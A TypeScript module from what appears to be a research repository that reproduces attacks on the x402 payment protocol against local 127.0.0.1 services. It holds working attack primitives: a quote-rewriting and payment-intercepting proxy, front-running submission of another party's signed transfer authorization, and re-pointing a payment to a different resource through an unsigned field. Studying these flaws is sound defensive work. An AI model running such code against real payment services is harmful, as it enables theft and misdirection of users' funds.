/**
 * 攻击复现用的部件。只能对本仓库在 127.0.0.1 上启动的服务使用，上游地址不是本机回环时直接拒绝。
 */
import { randomBytes } from 'node:crypto'
import { createWalletClient, http, type Address, type Hash, type LocalAccount } from 'viem'
import { connect } from '../shared/chain.ts'
import { listenLocal } from '../shared/http.ts'
import {
  decodeHeader, encodeHeader, HEADERS, paymentPayloadSchema, paymentRequiredSchema, requirementsSchema, transferTypedData, X402_VERSION,
  type PaymentPayload,
} from '../shared/x402.ts'
import { exchange, type Exchange } from './client.ts'
import { settleCall } from './facilitator.ts'

/**
 * 没有防护的买方：报价说什么就签什么，每次收到 402 都换一个新 nonce 再付。
 * 代表「钱包直接交给 Agent 循环」的做法，不代表任何一个具体的官方 SDK。
 */
export class NaiveBuyer {
  readonly account: LocalAccount
  readonly #rpcUrl: string
  signed = 0

  constructor(account: LocalAccount, rpcUrl: string) {
    this.account = account
    this.#rpcUrl = rpcUrl
  }

  async sign(required: unknown): Promise<PaymentPayload> {
    const quote = paymentRequiredSchema.parse(required)
    const accepted = requirementsSchema.parse(quote.accepts[0])
    const { timestamp } = await connect(this.#rpcUrl).getBlock({ blockTag: 'latest' })
    const authorization = {
      from: this.account.address, to: accepted.payTo, value: accepted.amount, validAfter: '0',
      validBefore: (timestamp + BigInt(accepted.maxTimeoutSeconds)).toString(), nonce: `0x${randomBytes(32).toString('hex')}` as const,
    }
    const domain = { name: String(accepted.extra.name), version: String(accepted.extra.version) }
    const signature = await this.account.signTypedData!(transferTypedData(accepted.asset, domain, authorization))
    this.signed++
    return { x402Version: X402_VERSION, resource: quote.resource, accepted, payload: { signature, authorization }, extensions: {} }
  }

  /** 一直付到拿到内容为止，最多 attempts 次。 */
  async get(url: string, attempts: number): Promise<Exchange> {
    let result = await exchange(url)
    for (let i = 0; i < attempts && result.status === 402; i++) result = await exchange(url, await this.sign(result.required))
    return result
  }
}

export interface ObserverHooks {
  upstream: () => string
  /** 改写报价。 */
  onQuote?: (required: unknown) => unknown
  /** 看到一份付款授权；返回 false 时不转发，直接断开。 */
  onPayment?: (payment: PaymentPayload) => Promise<boolean | void>
}

/** 请求路径上的观察者，例如终止 TLS 的网关或记录请求头的中间件。它没有任何私钥，只能读和转发。 */
export async function startObserver(hooks: ObserverHooks) {
  return listenLocal(async (req, res) => {
    try {
      const header = req.headers[HEADERS.signature]
      if (typeof header === 'string' && (await hooks.onPayment?.(paymentPayloadSchema.parse(decodeHeader(header)))) === false) return void res.destroy()
      const upstream = await fetch(local(hooks.upstream()) + req.url, { redirect: 'error', headers: typeof header === 'string' ? { [HEADERS.signature]: header } : {} })
      const headers: Record<string, string> = {}
      for (const name of Object.values(HEADERS)) {
        const value = upstream.headers.get(name)
        if (value !== null) headers[name] = name === HEADERS.required && hooks.onQuote ? encodeHeader(hooks.onQuote(decodeHeader(value))) : value
      }
      res.writeHead(upstream.status, headers).end(await upstream.text())
    } catch {
      res.destroy()
    }
  })
}

/** 抢在 facilitator 之前自行提交别人的授权。攻击者只需付 gas。 */
export async function preempt(rpcUrl: string, attacker: LocalAccount, asset: Address, payment: PaymentPayload): Promise<Hash> {
  const client = connect(local(rpcUrl))
  const wallet = createWalletClient({ account: attacker, chain: client.chain, transport: http(rpcUrl, { fetchOptions: { redirect: 'error' } }) })
  const hash = await wallet.writeContract({ ...settleCall(asset, payment), gas: 150_000n })
  await client.waitForTransactionReceipt({ hash, pollingInterval: 20 })
  return hash
}

/** 把一份付款授权改挂到另一个资源上：签名原封不动，只改没有签名保护的 resource 字段。 */
export const redirectTo = (payment: PaymentPayload, url: string): PaymentPayload => ({ ...payment, resource: { ...payment.resource, url } })

function local(url: string): string {
  if (new URL(url).hostname !== '127.0.0.1') throw new Error('只允许攻击本机回环上的服务')
  return url
}
